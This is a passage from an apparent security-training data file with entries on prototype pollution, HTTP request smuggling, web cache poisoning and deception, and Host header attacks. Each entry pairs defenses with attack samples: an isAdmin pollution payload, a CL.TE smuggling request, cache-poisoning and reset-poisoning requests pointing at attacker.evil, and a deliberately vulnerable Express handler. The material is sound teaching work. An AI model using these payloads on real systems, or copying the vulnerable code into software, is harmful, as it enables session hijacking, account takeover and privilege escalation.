const userPrefs = {};
deepMergeVulnerable(userPrefs, JSON.parse('{"__proto__":{"isAdmin":true}}'));
console.log(({}).isAdmin); // true across the entire Node process!`,
        annotation:
          "Iterating Object.keys(source) visits the own '__proto__' property produced by JSON.parse and merges directly into target['__proto__'] (Object.prototype).",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "merge-hardened.ts",
        code: `import { z } from "zod";

const PrefsSchema = z
  .object({
    theme: z.enum(["light", "dark"]).optional(),
    locale: z.string().max(16).optional(),
  })
  .strict();

const FORBIDDEN_KEYS = new Set(["__proto__", "constructor", "prototype"]);

export function safeMerge(
  target: Record<string, unknown>,
  rawInput: unknown
): Map<string, unknown> {
  const parsed = PrefsSchema.parse(rawInput);
  // Map.get() never walks Object.prototype, unlike obj[key] on a plain object
  const result = new Map<string, unknown>(Object.entries(target));

  for (const [key, val] of Object.entries(parsed)) {
    if (FORBIDDEN_KEYS.has(key) || !Object.hasOwn(parsed, key)) continue;
    result.set(key, val);
  }
  return result;
}`,
        annotation:
          "Validates strict allowed keys with Zod before touching objects, blocks prototype-chain keys, and returns a Map immune to prototype lookup.",
      },
      walkthrough: [
        "JSON.parse preserves '__proto__' as an enumerable own property on the parsed object.",
        "In deepMergeVulnerable, target['__proto__'] resolves via getter to Object.prototype, so assigning target[key].isAdmin mutates every plain object in the V8 isolate.",
        "In safeMerge, Zod .strict() rejects unexpected keys including '__proto__' and 'constructor' at the trust boundary, and storing configuration in a Map decouples key lookups from Object.prototype.",
        "To verify, post `{\"__proto__\":{\"isAdmin\":true}}` to both versions in a local Node lab. After the vulnerable call, `({}).isAdmin` is `true`. After the hardened call, Zod throws `unrecognized_keys` and `({}).isAdmin` stays `undefined`.",
      ],
    },
    caveats: [
      {
        title: "Non-Destructive Server-Side Detection",
        detail:
          "Polluting Object.prototype in production with destructive keys can crash an application globally. Testers use safe probes like status code overrides (e.g., __proto__.status = 510) or JSON spaces formatting rather than RCE payloads during discovery.",
      },
      {
        title: "Object.freeze(Object.prototype) Breaks Legacy Dependencies",
        detail:
          "Freezing Object.prototype stops mutation, but older polyfills or ORM libraries that monkey-patch prototypes at startup may fail if loaded after freezing.",
      },
      {
        title: "Node.js --disable-proto=throw Does Not Block constructor.prototype",
        detail:
          "The --disable-proto flag removes Object.prototype.__proto__ accessors, yet 'obj.constructor.prototype' remains reachable unless merge functions also block 'constructor' and 'prototype'.",
      },
    ],
    edgeCases: [
      {
        title: "Prototype Pollution Gadgets in Object.prototype vs Null-Prototype / Map",
        scenario:
          "An Express middleware builds an ACL lookup table using `const roles = {}` and checks `if (roles[userId]?.admin)`. Polluting `Object.prototype.admin = true` satisfies the check for every non-existent key, whereas `new Map()` or `Object.create(null)` returns `undefined`.",
        mitigation:
          "Always use `new Map()` or `Object.create(null)` for dynamic key-indexed dictionaries, and guard plain object property reads with `Object.hasOwn(obj, key)`.",
      },
      {
        title: "for..in Loop Pollution Amplification",
        scenario:
          "Code using `for (const k in obj)` without `Object.hasOwn(obj, k)` iterates over polluted properties added to `Object.prototype` (when enumerable), injecting unintended keys into SQL builders or HTTP headers.",
        mitigation:
          "Use `Object.entries()` or `Object.keys()`, which enumerate own properties only, and avoid `for..in` on untrusted or unguarded objects.",
      },
      {
        title: "URL Query Parsers Creating Nested Objects",
        scenario:
          "Libraries like qs or body-parser extended mode expand `?constructor[prototype][polluted]=1` into nested objects before application code sees `req.query`.",
        mitigation:
          "Upgrade qs/lodash to patched versions that ignore prototype keys and disable extended query nesting where flat strings suffice.",
      },
    ],
    detection: [
      {
        source: "WAF / API gateway request logs",
        signal:
          "Query strings or JSON bodies that contain `__proto__`, `constructor[prototype]`, `constructor.prototype` or a `prototype` key. Legitimate clients almost never send these. False positive: developer documentation or code-sharing features that store JavaScript text.",
      },
      {
        source: "Application logs",
        signal:
          "Zod `unrecognized_keys` errors that list `__proto__` or `constructor`, and `ERR_PROTO_ACCESS` exceptions when Node runs with `--disable-proto=throw`. Both show active probing against a control that held.",
      },
      {
        source: "Runtime canary / health check",
        signal:
          "A periodic in-process check that asserts `Object.getOwnPropertyNames(Object.prototype)` matches the startup snapshot and `({}).isAdmin === undefined`. Any drift means pollution already happened. Restart the worker and alert.",
      },
      {
        source: "Reverse proxy response logs",
        signal:
          "Unexpected HTTP 510 statuses or a sudden change in JSON response size for the same route. These are side effects of the non-destructive `status` and `json spaces` probes used to detect server-side pollution.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Client-Side and Server-Side Prototype Pollution labs (DOM XSS via gadget, privilege escalation, and child_process RCE).",
      tools: ["DOM Invader (Burp)", "Node.js --disable-proto", "Semgrep", "Zod"],
      verificationSteps: [
        "Run DOM Invader in Burp's embedded browser with Prototype Pollution enabled to detect client-side sources and DOM gadgets automatically.",
        "Send '{\"__proto__\":{\"json spaces\":10}}' to JSON endpoints and check whether response indentation changes (non-destructive server-side detection).",
        "Verify refactored endpoints reject '__proto__' and 'constructor' payloads with HTTP 400 and store dynamic lookups in Map.",
        "Run `npm audit` or an SCA tool and Semgrep's prototype-pollution rules in CI, and confirm no vulnerable `lodash`, `qs`, `minimist` or custom deep-merge helpers remain.",
      ],
    },
    relatedIds: [6, 17, 18, 25, 85],
  },
  {
    id: 20,
    slug: "20-http-request-smuggling-h2-tunneling",
    stageId: 1,
    title: "HTTP Request Smuggling & HTTP/2 Tunneling",
    type: "Offensive",
    difficulty: "Expert",
    summary:
      "Exploiting parsing discrepancies between front-end proxies and back-end servers to smuggle requests, capture other users' traffic, bypass access controls, or poison caches.",
    mentalModel:
      "Modern web infrastructure chains a front-end reverse proxy or CDN (which terminates client TLS/HTTP2 and multiplexes requests over pooled HTTP/1.1 TCP connections) to a back-end origin server. Because HTTP/1.1 has two competing framing mechanisms (Content-Length and Transfer-Encoding: chunked) and HTTP/2 uses binary length-prefixed frames that proxies downgrade to HTTP/1.1 text, any disagreement on where one request ends and the next begins lets an attacker inject a prefix onto the next victim's socket buffer. The smuggled request inherits the back-end connection's trust context, bypassing edge WAFs, stealing session cookies, or poisoning caches.",
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "RFC 9112 HTTP/1.1 Message Syntax and Routing",
      "RFC 9113 HTTP/2 (Section 8.2.1 Field Validity)",
      "CWE-444 Inconsistent Interpretation of HTTP Requests",
    ],
    subtopics: [
      {
        title: "CL.TE, TE.CL, and TE.TE Desynchronization",
        explanation:
          "In CL.TE, the front-end uses Content-Length while the back-end honors Transfer-Encoding: chunked; in TE.CL, the reverse occurs. In TE.TE, both support chunked encoding, but obfuscated headers (e.g., 'Transfer-Encoding: xchunked' or line folding) cause one hop to ignore Transfer-Encoding and fall back to Content-Length.",
        keyMechanism:
          "Exploit differing parser leniency when both Content-Length and Transfer-Encoding are present in an HTTP/1.1 request.",
      },
      {
        title: "HTTP/2 Downgrade Smuggling (H2.CL & H2.TE)",
        explanation:
          "HTTP/2 frames explicitly define body length, making Content-Length and Transfer-Encoding redundant; however, proxies downgrading HTTP/2 to HTTP/1.1 often copy attacker-supplied 'content-length' or 'transfer-encoding' headers into the serialized HTTP/1.1 stream without re-computing or rejecting them.",
        keyMechanism:
          "Send an HTTP/2 request with an explicit mismatched content-length or transfer-encoding header that the back-end HTTP/1.1 server obeys.",
      },
      {
        title: "HTTP/2 CRLF Header Injection & Request Tunneling",
        explanation:
          "HTTP/2 binary headers can embed '\\r\\n' characters inside header names or values if the front-end fails to sanitize them before serializing to HTTP/1.1. Even when back-end connections are not shared across users (preventing cross-user smuggling), attackers tunnel internal requests inside a single connection to bypass front-end path rules or steal internal headers.",
        keyMechanism:
          "Inject '\\r\\n' inside an HTTP/2 header value to split a single HTTP/2 stream into two HTTP/1.1 requests at the origin.",
      },
      {
        title: "End-to-End HTTP/2 & Strict RFC 9112 Normalization",
        explanation:
          "Eliminating HTTP/2-to-HTTP/1.1 downgrades by speaking HTTP/2 end-to-end removes framing ambiguity entirely. Where HTTP/1.1 back-ends remain, proxies must reject ambiguous CL+TE combinations, strip invalid characters (CR/LF/NUL) from HTTP/2 headers, and close tainted connections.",
        keyMechanism:
          "Use HTTP/2 end-to-end to the origin, or enforce strict HTTP/1.1 header validation and disable connection reuse for ambiguous frames.",
      },
    ],
    practicalExample: {
      title: "CL.TE Request Smuggling Attack and Strict Proxy Validation",
      scenario:
        "A CDN forwards HTTP/1.1 requests over a shared keep-alive TCP socket to an origin server; the CDN trusts Content-Length while the origin prioritizes Transfer-Encoding: chunked.",
      vulnerableOrAttack: {
        language: "http",
        filename: "smuggle-clte.http",
        code: `POST / HTTP/1.1
Host: target.example
Connection: keep-alive
Content-Length: 37
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: x`,
        annotation:
          "Lines end in CRLF. The front-end reads all 37 bytes per Content-Length and forwards them; back-end stops at chunk '0\\r\\n\\r\\n' and leaves 'GET /admin HTTP/1.1' queued to prefix the next user's request.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "envoy-strict-h2.yaml",
        code: `# Envoy edge proxy hardening: end-to-end HTTP/2 + strict RFC 9112 validation
static_resources:
  clusters:
    - name: backend_origin
      typed_extension_protocol_options:
        envoy.extensions.upstreams.http.v3.HttpProtocolOptions:
          "@type": type.googleapis.com/envoy.extensions.upstreams.http.v3.HttpProtocolOptions
          explicit_http_config:
            http2_protocol_options: {}
  listeners:
    - name: public_https
      filter_chains:
        - filters:
            - name: envoy.filters.network.http_connection_manager
              typed_config:
                "@type": type.googleapis.com/envoy.extensions.filters.network.http_connection_manager.v3.HttpConnectionManager
                http2_protocol_options:
                  allow_connect: false
                headers_with_underscores_action: REJECT_REQUEST
                stream_error_on_invalid_http_message: true`,
        annotation:
          "Forces HTTP/2 upstream connections (removing HTTP/1.1 framing ambiguity) and immediately terminates streams with malformed or conflicting headers.",
      },
      walkthrough: [
        "In smuggle-clte.http, the front-end sees Content-Length: 37 and forwards the entire body (including 'GET /admin HTTP/1.1') to the backend pool.",
        "The backend obeys Transfer-Encoding: chunked, terminates the first request at the zero-length chunk '0', and interprets 'GET /admin HTTP/1.1\\r\\nX-Ignore: x' as the start of a second request.",
        "When the next legitimate user sends a request down the same keep-alive socket, their headers (including Cookie or Authorization) get appended under 'X-Ignore: x', exposing or hijacking their session.",
        "In envoy-strict-h2.yaml, configuring explicit HTTP/2 upstream framing and strict message validation prevents ambiguous CL/TE and CRLF smuggling.",
      ],
    },
    caveats: [
      {
        title: "Request Smuggling Can Desync Your Own Test Traffic",
        detail:
          "Leaving partial requests on a shared production socket can capture live customer requests; use differential timing probes (pause-based or chunk-wait checks) and explicit target headers like 'Foo: bar' during authorized testing.",
      },
      {
        title: "HTTP/2 Front-End Does Not Guarantee Immunity",
        detail:
          "Most CDNs speak HTTP/2 to clients while silently downgrading to HTTP/1.1 to origins, making H2.CL and H2.TE common even on modern stacks.",
      },
      {
        title: "0.CL Desync and Response Queue Poisoning",
        detail:
          "In 0.CL the front-end treats the body as empty while the back-end waits for the Content-Length bytes. It was long seen as a deadlock, until 2025 PortSwigger research ('HTTP/1.1 Must Die') used early-response gadgets to make it exploitable. Response queue poisoning is a separate outcome: a complete smuggled request makes the back-end emit one extra response, so later responses on that connection go to the wrong client. Test for both, not only CL.TE.",
      },
    ],
    edgeCases: [
      {
        title: "CL.TE vs TE.CL vs H2.CL Framing Ambiguity",
        scenario:
          "An AWS/Nginx proxy strips malformed Transfer-Encoding variations in HTTP/1.1, yet forwards an HTTP/2 request containing a conflicting `content-length` header verbatim over an HTTP/1.1 backend pipe (H2.CL).",
        mitigation:
          "Drop or reject HTTP/2 requests with explicit `transfer-encoding`, reject mismatched `content-length`, and migrate upstream links to HTTP/2.",
      },
      {
        title: "Pause-Based Desync (CL.0) on Static Endpoints",
        scenario:
          "A server ignores Content-Length on endpoints like `/favicon.ico` or `/redirect` (treating the request as 0-body immediately) while the proxy forwards the body bytes, creating a CL.0 desync.",
        mitigation:
          "Ensure backend servers always consume or close the connection if unexpected body bytes arrive on endpoints that do not accept bodies.",
      },
      {
        title: "H2 Request Tunneling via :path or Header CRLF",
        scenario:
          "When connections are NOT shared, injecting `\\r\\n` into an HTTP/2 header or `:path` pseudo-header splits a request inside a single backend tunnel to access `/internal` or reflect internal proxy headers.",
        mitigation:
          "Reject any HTTP/2 header name, value, or `:path` containing CR (`0x0d`), LF (`0x0a`), or NUL (`0x00`) at the edge proxy.",
      },
    ],
    detection: [
      {
        source: "Edge proxy / load balancer access logs",
        signal:
          "Requests that carry both `Content-Length` and `Transfer-Encoding`, obfuscated TE values (`xchunked`, leading space, tab, duplicate TE headers), or HTTP/2 requests that include `transfer-encoding`. Count edge 400s for these per client. False positive: a few broken legacy SDKs.",
      },
      {
        source: "Origin access logs correlated with edge logs",
        signal:
          "Origin requests with no matching edge request ID, requests to edge-blocked paths such as `/admin`, or odd methods like `GPOST` (a classic artifact of a smuggled prefix merging with the next request). Join edge and origin logs on a forwarded request ID header.",
      },
      {
        source: "Origin and APM error metrics",
        signal:
          "Bursts of 400, 405, 408 or upstream timeout errors on pooled keep-alive connections, and support tickets about users seeing another user's page. These are symptoms of response queue poisoning. Close and recycle upstream connections after any framing error.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger HTTP Request Smuggling labs (CL.TE, TE.CL, H2.CL, H2.TE, H2 CRLF tunneling, and CL.0) using Burp Suite HTTP Request Smuggler.",
      tools: ["Burp Suite Repeater", "HTTP Request Smuggler (BApp)", "smuggler.py", "Envoy / Nginx"],
      verificationSteps: [
        "Execute timing-based CL.TE and TE.CL differential probes in Burp Repeater with Content-Length auto-update disabled.",
        "Test HTTP/2 downgrade behavior by injecting an explicit 'content-length' mismatch and a '\\r\\n' inside a header value in Burp Inspector.",
        "Confirm edge proxy rejects conflicting CL+TE headers with HTTP 400 and speaks HTTP/2 cleanly to the upstream.",
        "Build a local lab with docker compose: an HAProxy or Nginx front-end in front of a deliberately lenient HTTP/1.1 back-end. Reproduce the CL.TE desync, then apply the strict config and rerun the HTTP Request Smuggler scan until it reports no findings.",
      ],
    },
    relatedIds: [12, 21, 22, 30],
  },
  {
    id: 21,
    slug: "21-web-cache-poisoning-deception",
    stageId: 1,
    title: "Web Cache Poisoning & Web Cache Deception",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Manipulating unkeyed inputs to serve malicious cached responses to other users (poisoning) or tricking caches into storing another user's private page (deception).",
    mentalModel:
      "Shared caches (CDNs, Varnish, Nginx proxy_cache) sit in front of origin servers and map HTTP responses using a 'cache key' (typically scheme, host, and path). Web Cache Poisoning exploits inputs excluded from that cache key ('unkeyed inputs' like X-Forwarded-Host, cookies, or cloaked query parameters) that still influence the origin's response, causing the cache to store and serve an attacker's XSS or redirect payload to every subsequent visitor. Web Cache Deception flips the flaw: the attacker lures an authenticated victim to a crafted URL that the origin routes dynamically to their private profile while the cache mistakes it for a public static asset (e.g., /profile/x.css) and caches it publicly.",
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "OWASP Top 10:2025 A01 Broken Access Control",
      "RFC 9111 HTTP Caching",
      "CWE-524 Use of Cache Containing Sensitive Information",
      "CWE-349 Acceptance of Extraneous Untrusted Data With Trusted Data",
    ],
    subtopics: [
      {
        title: "Unkeyed Header & Cookie Poisoning",
        explanation:
          "Origins often honor headers like X-Forwarded-Host, X-Host, X-Forwarded-Scheme, or X-Original-URL to build canonical links, script URLs, or redirects. When the CDN keys only on Host + URI, injecting an attacker domain into X-Forwarded-Host poisons the cached page for all users.",
        keyMechanism:
          "Discover unkeyed inputs with Param Miner using a cache-buster parameter (?cb=123) so live traffic is unaffected during probing.",
      },
      {
        title: "Fat GET & Parameter Cloaking",
        explanation:
          "Caches typically omit request bodies on GET requests or strip UTM/analytics query parameters from the cache key. If the backend framework parses a body on a GET request (fat GET) or treats ';' differently from '&' (Ruby/Rails vs Python/CDN), attackers smuggle unkeyed parameters into the backend handler.",
        keyMechanism:
          "Exploit delimiter discrepancies (?utm_content=1;callback=evil) where the cache ignores utm_content while the backend splits on ';'.",
      },
      {
        title: "Web Cache Deception via Path & Delimiter Normalization",
        explanation:
          "If a backend uses path prefixes or ignores suffixes after a delimiter (e.g., `/api/me;foo.js` or `/account/nonexistent.css`), the authenticated victim's browser receives their private JSON/HTML. Meanwhile, the CDN sees `.css` or `.js` and stores the personalized response under a public cache key.",
        keyMechanism:
          "Cache-control headers must never rely solely on file extensions; dynamic endpoints must explicitly emit Cache-Control: no-store, private.",
      },
      {
        title: "Vary Hardening & Explicit Cache Directives",
        explanation:
          "Preventing cache attacks requires stripping or ignoring untrusted forwarding headers at the edge, ensuring sensitive endpoints return 'Cache-Control: no-store, private', normalizing paths identically across CDN and origin, and pinning static caching rules strictly to immutable static asset prefixes (e.g., /static/).",
        keyMechanism:
          "Never cache authenticated responses; force Cache-Control: no-store on personalized routes and normalize path delimiters at the edge.",
      },
    ],
    practicalExample: {
      title: "Unkeyed X-Forwarded-Host Cache Poisoning and Edge Normalization",
      scenario:
        "A CDN caches '/home' keyed only on Host and path, while the origin server reads X-Forwarded-Host to construct an absolute script import URL.",
      vulnerableOrAttack: {
        language: "http",
        filename: "cache-poison-attack.http",
        code: `GET /home?cb=test123 HTTP/1.1
Host: app.example
X-Forwarded-Host: attacker.evil

# Vulnerable origin renders and CDN caches for 300s:
# HTTP/1.1 200 OK
# Cache-Control: public, max-age=300
# <script src="https://attacker.evil/assets/app.js"></script>`,
        annotation:
          "Because X-Forwarded-Host is absent from the CDN cache key, poisoning the entry without ?cb=test123 serves the attacker's script URL to every visitor.",
      },
      hardenedOrDefense: {
        language: "nginx",
        filename: "edge-cache-hardening.conf",
        code: `# Edge cache that never trusts client routing headers and only caches /static/
proxy_cache_path /var/cache/nginx keys_zone=edge:50m max_size=2g inactive=10m;

server {
  listen 443 ssl;
  http2 on;
  server_name app.example;
  ssl_certificate     /etc/nginx/tls/app.example.crt;
  ssl_certificate_key /etc/nginx/tls/app.example.key;

  # Overwrite (never pass through) headers the origin might reflect
  proxy_set_header Host              $host;
  proxy_set_header X-Forwarded-Host  $host;
  proxy_set_header X-Forwarded-Proto $scheme;
  proxy_set_header X-Host            "";
  proxy_set_header X-Original-URL    "";
  proxy_set_header X-Rewrite-URL     "";

  # Public cache only for immutable assets under one exact prefix
  location /static/ {
    proxy_cache edge;
    proxy_cache_key "$scheme$host$uri";
    proxy_cache_valid 200 1h;
    proxy_hide_header Set-Cookie;
    proxy_ignore_headers Set-Cookie;
    proxy_pass http://origin;
  }

  # Everything else is dynamic: never stored, whatever the extension
  location / {
    proxy_no_cache 1;
    proxy_cache_bypass 1;
    proxy_hide_header Cache-Control;
    add_header Cache-Control "no-store, private" always;
    proxy_pass http://origin;
  }
}`,
        annotation:
          "Neutralizes unkeyed header reflection at ingress and confines public caching to canonical /static/ paths rather than global extension rules.",
      },
      walkthrough: [
        "First, probe with a benign cache buster (?cb=test123) and X-Forwarded-Host: attacker.evil so only the isolated test key is modified.",
        "Confirm X-Cache: miss turns to X-Cache: hit on the second request and that attacker.evil appears in the rendered HTML.",
        "For remediation, strip or overwrite client-supplied X-Forwarded-Host at the edge, use relative URLs ('/assets/app.js') on the origin, and enforce prefix-based caching rather than extension-based caching.",
        "Retest after the change: the same request with `?cb=test124` and the forged header now renders the real host, and an authenticated `GET /account/x.css` returns `Cache-Control: no-store, private` with `X-Cache: MISS` on every repeat.",
      ],
    },
    caveats: [
      {
        title: "Always Use a Cache Buster During Poisoning Tests",
        detail:
          "Testing without a unique query string or header can poison the live homepage for thousands of real users and trigger an incident.",
      },
      {
        title: "Vary Header Can Cause Cache DoS or Fail Open",
        detail:
          "Adding Vary: User-Agent fragments cache hit ratios, while Vary: X-Forwarded-Host is still dangerous if the origin reflects headers inconsistently across proxies.",
      },
      {
        title: "Cache Deception Requires Unauthenticated Retrieval",
        detail:
          "In a deception test, confirm that a second unauthenticated request (without cookies) retrieves the victim's private body via X-Cache: hit.",
      },
    ],
    edgeCases: [
      {
        title: "Cache Key Normalization Mismatch (Trailing Slash / Case / Encoded Delimiters)",
        scenario:
          "The CDN treats `/account%2fprofile.css` as a cacheable `.css` file and normalizes `%2f` only after caching, whereas the origin decodes `%2f` before routing and serves `/account/profile` with user PII.",
        mitigation:
          "Perform URL decoding and dot-segment normalization once at the edge before both cache-key calculation and upstream forwarding, and enforce `Cache-Control: no-store` on `/account/*`.",
      },
      {
        title: "Rack / Bottle Semicolon Parameter Cloaking",
        scenario:
          "An attacker requests `/home?utm_source=1;callback=alert(1)` where the CDN strips `utm_source` as a single unkeyed parameter up to `&`, while the backend splits query parameters on both `&` and `;`.",
        mitigation:
          "Disable semicolon query splitting in backend frameworks and avoid excluding arbitrary query parameters from CDN cache keys.",
      },
      {
        title: "Cache-Poisoned Denial of Service (CPDoS)",
        scenario:
          "An unkeyed header makes the origin fail: an oversized header (HHO), a bad control character (HMC), or `X-HTTP-Method-Override: DELETE` (HMO). The origin returns 400 or 404, and a CDN that caches error responses serves that error to every visitor of the URL.",
        mitigation:
          "Do not cache 4xx and 5xx responses, or cap them at a few seconds. Align header size limits between CDN and origin, and strip method-override headers at the edge.",
      },
    ],
    detection: [
      {
        source: "CDN / edge cache logs",
        signal:
          "Responses served as cache HIT for paths under `/account`, `/api` or `/profile`, or any HIT on a response that originally set `Set-Cookie` or `Cache-Control: private`. Any such HIT is a deception or misconfiguration incident.",
      },
      {
        source: "WAF / reverse proxy request logs",
        signal:
          "Requests that carry `X-Forwarded-Host`, `X-Host`, `X-Original-URL`, `X-Rewrite-URL` or `X-Forwarded-Scheme` from the internet, and bursts of random cache-buster parameters from one client (Param Miner pattern). False positive: corporate proxies that add `X-Forwarded-*`.",
      },
      {
        source: "Synthetic monitoring",
        signal:
          "A canary fetches key cached pages without cookies every minute and diffs script `src` hosts, canonical links and redirect targets against an allowlist. A foreign host in cached HTML means the cache is already poisoned. Purge and alert.",
      },
      {
        source: "CDN error-rate metrics",
        signal:
          "A sudden rise in cached 400 or 404 responses for a normally healthy URL. This is the CPDoS signature. False positive: a real broken deploy, so check origin error rate too.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Web Cache Poisoning and Web Cache Deception labs (unkeyed headers, parameter cloaking, fat GET, and delimiter-based cache deception).",
      tools: ["Burp Suite Param Miner", "curl", "Nginx / Varnish"],
      verificationSteps: [
        "Run Param Miner 'Guess headers' with a cache-buster parameter on a cached endpoint to uncover unkeyed reflection.",
        "Send an authenticated request to '/profile/nonexistent.css' and then fetch the identical URL unauthenticated; confirm it does not return X-Cache: hit with private data.",
        "Verify dynamic endpoints emit 'Cache-Control: no-store, private' regardless of trailing extensions or matrix semicolons.",
        "In a local Docker lab with the hardened Nginx config, repeat the poisoning request with `X-Forwarded-Host: attacker.example` and confirm the origin receives `X-Forwarded-Host: app.example` in its logs.",
      ],
    },
    relatedIds: [6, 20, 22, 30],
  },
  {
    id: 22,
    slug: "22-http-host-header-attacks",
    stageId: 1,
    title: "HTTP Host Header Attacks",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Manipulating the Host header to trigger password reset poisoning, bypass host-based access controls, or route requests to internal systems.",
    mentalModel:
      "Because multiple websites share a single IP address via virtual hosting, the HTTP Host header tells servers which tenant or domain received the request. When an application treats req.headers.host (or forwarding headers like X-Forwarded-Host) as a trusted constant to generate password reset links, redirect URLs, or internal routing targets, attackers can substitute their own domain. At the infrastructure layer, mismatched Host parsing between a load balancer and origin server allows routing-based SSRF or access to internal-only admin virtual hosts.",
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "OWASP ASVS 5.0 V13 Configuration",
      "CWE-640 Weak Password Recovery Mechanism for Forgotten Password",
      "CWE-918 Server-Side Request Forgery (routing-based SSRF)",
      "CWE-20 Improper Input Validation",
    ],
    subtopics: [
      {
        title: "Password Reset Poisoning",
        explanation:
          "When a forgot-password handler builds 'https://' + req.headers.host + '/reset?token=' + token, an attacker submits the victim's email with Host: attacker.evil. When the victim clicks the emailed link, their secret reset token is sent directly to the attacker's server.",
        keyMechanism:
          "Application generates absolute security-sensitive links from the incoming Host or X-Forwarded-Host header instead of a static configured canonical origin.",
      },
      {
        title: "Virtual Host & Host-Based Access Control Bypass",
        explanation:
          "Internal admin panels or 'localhost'-only health checks often trust Host: localhost or Host: 127.0.0.1 instead of real authentication. Sending a request to the public TLS endpoint with a forged internal Host header bypasses naive perimeter checks.",
        keyMechanism:
          "Virtual host routing trusts the Host header while edge proxies forward arbitrary Host values unless pinned.",
      },
      {
        title: "Ambiguous Host Headers & Absolute-Form URI Discrepancies",
        explanation:
          "Sending two Host headers (Host: legitimate.com followed by Host: evil.com) or an HTTP/1.1 absolute-form request line ('GET https://legitimate.com/reset HTTP/1.1' paired with 'Host: evil.com') splits front-end routing from back-end link generation.",
        keyMechanism:
          "Front-end routes using the request-line URL or first Host header, while backend frameworks read the second Host header.",
      },
      {
        title: "Routing-Based SSRF via Host Manipulation",
        explanation:
          "Reverse proxies configured with dynamic proxy_pass rules or DNS lookups on the Host header can be coerced into connecting to internal RFC 1918 IP addresses or cloud metadata endpoints when Host: 169.254.169.254 is supplied.",
        keyMechanism:
          "Bind virtual hosts explicitly with a strict default-deny catch-all server block and validate Host against a static domain allowlist.",
      },
    ],
    practicalExample: {
      title: "Password Reset Host Header Poisoning and Canonical Base URL Enforcement",
      scenario:
        "An authentication service generates password reset emails using Express req.get('host'), allowing an attacker to hijack reset tokens.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "reset-vulnerable.js",
        code: `import express from "express";
const app = express();
app.set("trust proxy", true); // trusts X-Forwarded-* from ANY client

app.post("/forgot-password", async (req, res) => {
  const { email } = req.body;
  const token = await issueResetToken(email);

  // Vulnerable: with trust proxy on, req.hostname returns the client-sent X-Forwarded-Host
  const resetUrl = \`https://\${req.hostname}/reset?token=\${token}\`;
  await sendEmail(email, \`Reset your password: \${resetUrl}\`);
  res.json({ ok: true });
});

// Attack request:
// POST /forgot-password HTTP/1.1
// Host: victim.example
// X-Forwarded-Host: attacker.evil`,
        annotation:
          "With Express 'trust proxy' set to true, req.hostname reads X-Forwarded-Host verbatim from any client, so the victim's reset token is emailed inside a link to attacker.evil. Without trust proxy the same flaw appears when code reads the Host header directly.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "reset-hardened.ts",
        code: `import express from "express";

const app = express();
const ALLOWED_HOSTS = new Set(["app.example.com", "www.example.com"]);
const CANONICAL_ORIGIN = "https://app.example.com";

// 1. Reject unrecognized or duplicate Host headers (trust proxy stays off)
app.use((req, res, next) => {
  // Node keeps only the first Host header in req.headers, so count duplicates in rawHeaders
  const hostCount = req.rawHeaders.filter((name, i) => i % 2 === 0 && name.toLowerCase() === "host").length;
  const rawHost = (req.headers.host ?? "").toLowerCase().replace(/:443$/, "");
  if (hostCount !== 1 || !ALLOWED_HOSTS.has(rawHost)) {
    return res.status(400).json({ error: "Invalid Host header" });
  }
  next();
});

app.post("/forgot-password", async (req, res) => {
  const { email } = req.body;
  const token = await issueResetToken(email);

  // 2. Construct security links strictly from server-configured canonical origin
  const resetUrl = new URL("/reset", CANONICAL_ORIGIN);
  resetUrl.searchParams.set("token", token);
  await sendEmail(email, \`Reset your password: \${resetUrl.toString()}\`);
  res.json({ ok: true });
});`,
        annotation:
          "Enforces an exact Host allowlist with port normalization, detects duplicate Host headers through rawHeaders (req.headers silently keeps only the first), leaves trust proxy off, and builds reset URLs only from a static CANONICAL_ORIGIN.",
      },
      walkthrough: [
        "In reset-vulnerable.js, an attacker sends victim@example.com in the POST body with 'X-Forwarded-Host: attacker.evil' (or a forged Host header).",
        "Express returns attacker.evil from req.hostname, emailing a link pointing to https://attacker.evil/reset?token=... directly to the victim.",
        "In reset-hardened.ts, middleware rejects unknown or duplicate Host headers with 400, and the email builder uses CANONICAL_ORIGIN rather than any request header.",
        "Even if the victim never clicks, mail scanners and link previewers may fetch the poisoned link. So also make reset tokens single-use, short-lived (15 to 30 minutes), and invalidate them when a new reset is requested.",
      ],
    },
    caveats: [
      {
        title: "Express trust proxy Enables X-Forwarded-Host Spoofing",
        detail:
          "Setting app.set('trust proxy', true) makes Express req.hostname (and req.host in Express 5) trust the client-supplied X-Forwarded-Host. Set trust proxy to the exact hop count or proxy IPs, and make the edge proxy overwrite X-Forwarded-Host unconditionally.",
      },
      {
        title: "Prefix, Suffix and Port Checks Are Easy to Get Wrong",
        detail:
          "`host.startsWith('app.example.com')` accepts `app.example.com.attacker.evil`, and `host.endsWith('example.com')` accepts `evilexample.com`. The Host value may also include a port (`app.example.com:443` or `app.example.com:1@evil`). Parse the port off, lowercase, and compare with exact set membership.",
      },
      {
        title: "Framework Helpers Silently Read the Host Header",
        detail:
          "Django `request.build_absolute_uri()`, Rails `url_for`, Laravel `url()` and Spring `ServletUriComponentsBuilder.fromCurrentRequest()` all derive the origin from the request. Configure `ALLOWED_HOSTS` (Django), `config.hosts` (Rails 6+), or a fixed base URL, and audit every email template that builds absolute links.",
      },
    ],
    edgeCases: [
      {
        title: "Duplicate Host Headers & Absolute-Form URI Split",
        scenario:
          "A front-end CDN validates the request line 'GET https://app.example.com/forgot HTTP/1.1' and forwards a second 'Host: evil.com' header that the origin framework uses for URL generation.",
        mitigation:
          "Configure the edge proxy to reject requests containing multiple Host headers or mismatched request-target authorities, and hardcode CANONICAL_ORIGIN in backend config.",
      },
      {
        title: "Nginx Catch-All Default Server Block",
        scenario:
          "An Nginx virtual host defines 'server_name app.example.com' without an explicit catch-all 'default_server' block, causing requests with Host: evil.com to fall through to the first configured site.",
        mitigation:
          "Add an explicit 'listen 443 ssl default_server; return 444;' block in Nginx so unrecognized Host headers are dropped before reaching applications.",
